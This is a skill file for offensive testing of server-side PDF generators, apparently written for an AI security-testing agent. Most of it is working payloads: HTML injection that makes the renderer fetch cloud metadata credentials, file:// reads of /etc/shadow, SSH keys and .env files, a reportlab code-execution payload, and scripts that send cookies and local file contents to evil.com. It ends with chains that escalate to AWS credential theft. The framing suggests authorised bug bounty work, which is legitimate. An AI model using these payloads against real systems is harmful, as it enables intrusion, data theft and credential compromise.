---
name: pdf-generation-attacks
description: "HTML-to-PDF injection, PDF SSRF via server-side renderers (wkhtmltopdf, Chromium headless, WeasyPrint), PDF.js XSS (CVE-2024-4367), PDF action injection, and XSS-to-data-exfiltration in generated PDFs."
---

# PDF Generation Attacks

## Overview

Server-side PDF generators (wkhtmltopdf, Chromium headless, WeasyPrint, Puppeteer, Prince,
reportlab) accept HTML/CSS input and render it into PDF. When user-controlled data is
concatenated into the HTML template without sanitization, it creates injection vectors for:
- **SSRF** — make the PDF renderer fetch internal URLs
- **Local File Read** — read server-side files via `file://` protocol
- **XSS in PDF** — inject JavaScript that executes when the PDF is opened
- **Remote Code Execution** — via renderer-specific bugs (CVE-2023-33733, CVE-2024-4367)

PortSwigger Top 10 Web Hacking Techniques 2024: **#7** (CVE-2024-4367 PDF.js).
Intigriti 2025 Guide: "Exploiting PDF Generators: A Complete Guide."

## Attack Surface Signals

```
# URL patterns that suggest PDF generation
/api/generate-pdf
/api/export/pdf
/invoice/download
/receipt/pdf
/report/export?format=pdf
/api/render
/print?url=
/screenshot
/convert/html-to-pdf
```

```
# Response headers indicating PDF generation
Content-Type: application/pdf
Content-Disposition: attachment; filename="report.pdf"
X-Powered-By: wkhtmltopdf
Server: WeasyPrint
```

```
# Tech stack signals
# wkhtmltopdf — most common, uses QtWebKit (old, file:// enabled by default)
# Puppeteer/Playwright — headless Chromium
# WeasyPrint — Python, CSS-focused
# Prince — commercial, JavaScript enabled
# reportlab — Python, vulnerable to CVE-2023-33733
# mPDF / TCPDF / DOMPDF — PHP libraries
```

## Phase 1 — Detect PDF Generation

### Identify User Input in PDF Output
```bash
# Submit HTML markup in every user-controlled field that appears in PDF output
# Invoice fields, report names, addresses, comments, profile bios

# Basic HTML injection test
<h1>INJECTED</h1>

# If the PDF renders "INJECTED" as a heading → HTML injection confirmed
```

### Identify the PDF Engine
```html
<!-- Inject metadata-revealing payloads -->
<img src="https://COLLABORATOR.burpcollaborator.net/detect?engine=test">

<!-- wkhtmltopdf detection (renders JavaScript, uses QtWebKit) -->
<script>document.write(navigator.userAgent)</script>

<!-- Check PDF metadata -->
exiftool downloaded.pdf | grep -i "creator\|producer"
# "wkhtmltopdf", "Chromium", "WeasyPrint", "Prince", "reportlab"
```

## Phase 2 — SSRF via PDF Generator

### Internal Service Discovery
```html
<!-- Inject into user-controlled field rendered in PDF -->
<iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="600"></iframe>

<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">

<link rel="stylesheet" href="http://internal-service:8080/api/admin">

<script>
  var x = new XMLHttpRequest();
  x.open("GET", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", false);
  x.send();
  document.write("<pre>" + x.responseText + "</pre>");
</script>
```

### Cloud Metadata Endpoints
```html
<!-- AWS -->
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe>

<!-- GCP -->
<iframe src="http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
        style="width:800px;height:600px"></iframe>

<!-- Azure -->
<iframe src="http://169.254.169.254/metadata/instance?api-version=2021-02-01"
        style="width:800px;height:600px"></iframe>
```

### Blind SSRF Detection
```html
<!-- When output is not visible in PDF, use OOB -->
<img src="http://COLLABORATOR.oastify.com/ssrf-pdf">
<link rel="stylesheet" href="http://COLLABORATOR.oastify.com/css-ssrf">
<script>fetch('http://COLLABORATOR.oastify.com/js-ssrf')</script>

<!-- DNS-only detection -->
<img src="http://pdf-ssrf.COLLABORATOR.oastify.com/x.png">
```

## Phase 3 — Local File Read

### wkhtmltopdf (QtWebKit — file:// enabled by default)
```html
<iframe src="file:///etc/passwd" width="800" height="600"></iframe>
<img src="x" onerror="document.write('<iframe src=file:///etc/passwd></iframe>')">

<script>
  var x = new XMLHttpRequest();
  x.open("GET", "file:///etc/passwd", false);
  x.send();
  document.write("<pre>" + x.responseText + "</pre>");
</script>
```

### Critical Files to Read
```html
<!-- Linux -->
file:///etc/passwd
file:///etc/shadow
file:///etc/hostname
file:///proc/self/environ
file:///proc/self/cmdline
file:///home/ubuntu/.ssh/id_rsa
file:///app/.env
file:///var/www/html/config.php

<!-- Windows -->
file:///C:/Windows/System32/drivers/etc/hosts
file:///C:/inetpub/wwwroot/web.config
```

### Bypass file:// Restrictions
```html
<!-- URL encoding -->
<iframe src="file:///etc/%70asswd"></iframe>

<!-- Redirect chain: external URL → 302 → file:// -->
<!-- Set up redirect on attacker server: -->
<!-- HTTP 302 Location: file:///etc/passwd -->
<iframe src="http://evil.com/redirect-to-file"></iframe>

<!-- SVG with external reference -->
<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'>
  <foreignObject width='100%' height='100%'>
    <iframe xmlns='http://www.w3.org/1999/xhtml' src='file:///etc/passwd'/>
  </foreignObject>
</svg>">
```

## Phase 4 — XSS in Generated PDFs

### Stored XSS via PDF Fields
```html
<!-- Inject into fields that become PDF content -->
<!-- Invoice name, report title, address fields -->

<script>
  // Exfiltrate data when PDF is opened in browser's PDF viewer
  fetch('https://evil.com/steal?cookie=' + document.cookie);
</script>

<!-- If CSP blocks inline scripts -->
<img src=x onerror="fetch('https://evil.com/steal?data='+document.cookie)">
```

### CVE-2024-4367 — Arbitrary JS in PDF.js
PDF.js (used by Firefox, Chrome PDF viewer, many web apps) had a vulnerability where
specially crafted font definitions in a PDF could execute arbitrary JavaScript when the
PDF was rendered in the browser.

```
# Impact: Any website that embeds PDF.js to display user-uploaded PDFs
# is vulnerable to stored XSS via a malicious PDF file
# Exploitation: craft a PDF with malicious Type1 font glyph definitions
# that break out of the font parser into executable context
```

### PDF Action Injection
```
% Inject into PDF string fields (URI, JavaScript actions)
% If parentheses/backslashes are unescaped in PDF generation:

/URI (javascript:alert(document.cookie))
/JS (app.alert('XSS'))

% Parenthesis escape to break out of PDF string:
/URI (http://legit.com) /JS (app.launchURL('http://evil.com'))
```

## Phase 5 — Server-Side Code Execution

### reportlab CVE-2023-33733
```python
# reportlab before 3.6.13 allows code injection via crafted HTML color attribute
# Payload in HTML that gets rendered to PDF:
<para><font color="[[[getattr(pow, Word('__globals__'))['os'].system('id')]]]">
  test</font></para>
```

### wkhtmltopdf with --enable-local-file-access
```html
<!-- If wkhtmltopdf runs with --enable-local-file-access (common misconfiguration) -->
<script>
  // Read and exfiltrate any local file
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'file:///proc/self/environ', false);
  xhr.send();
  // Send to attacker
  new Image().src = 'https://evil.com/exfil?data=' + btoa(xhr.responseText);
</script>
```

## Phase 6 — Escalation Chains

### HTML Injection → SSRF → AWS Credentials → RCE
```
1. Find HTML injection in PDF-rendered field (invoice address)
2. Inject <iframe src="http://169.254.169.254/latest/meta-data/iam/...">
3. Download PDF, read AWS credentials from rendered content
4. Use credentials: aws sts get-caller-identity
5. Enumerate permissions → S3/Lambda/EC2 access
```

### HTML Injection → File Read → Source Code → More Bugs
```
1. Inject file:///proc/self/environ → discover app paths
2. Read file:///app/.env → database credentials, API keys
3. Read source code → find more vulnerabilities
```

### Stored XSS in PDF → Target Opens → Session Theft
```
1. Inject JS payload into user-controlled PDF field
2. Generated PDF contains stored XSS
3. Admin/victim opens PDF in browser (PDF.js renders it)
4. JavaScript executes in the app's origin context
5. Session cookie / CSRF token exfiltrated
```

## Severity Classification

| Finding | Severity |
|---|---|
| SSRF → cloud metadata credentials | Critical |
| Local file read (secrets, keys, source code) | High-Critical |
| Stored XSS via PDF.js (CVE-2024-4367 class) | High |
| Blind SSRF (DNS/HTTP callback only) | Medium |
| HTML injection in PDF (no SSRF/XSS) | Low-Medium |
| PDF renders user HTML but no sensitive data reachable | Informational |

## False-Positive Gates

1. **HTML injection confirmed but no SSRF/file read** — verify that `<iframe>`,
   `<script>`, `<link>`, and `<img>` tags actually trigger server-side requests
   (not just rendered as text in PDF)
2. **SSRF confirmed but metadata endpoint returns 404** — the cloud metadata
   service may not be reachable from the PDF rendering server
3. **file:// blocked** — many modern PDF generators disable `file://` protocol
   by default; try redirect chains and SVG bypass

## Related Skills

- `ssrf` — SSRF exploitation (PDF generators are a common SSRF vector)
- `xss` — XSS via PDF.js and stored XSS in generated PDFs
- `file-upload-vulnerabilities` — malicious PDF upload for CVE-2024-4367
- `command-injection` — RCE via reportlab/Ghostscript code injection
- `cloud-metadata-ssrf` — cloud credential theft via PDF SSRF
- `latex-injection` — related document rendering injection class

## Disclosed References

- Intigriti, "Exploiting PDF Generators: A Complete Guide" (Jan 2025)
- CVE-2024-4367 — PDF.js arbitrary JS execution (PortSwigger Top 10 2024 #7)
- CVE-2023-33733 — reportlab code injection
- PortSwigger, "Portable Data exFiltration" (Gareth Heyes)
- HackTricks, "PDF Injection" documentation
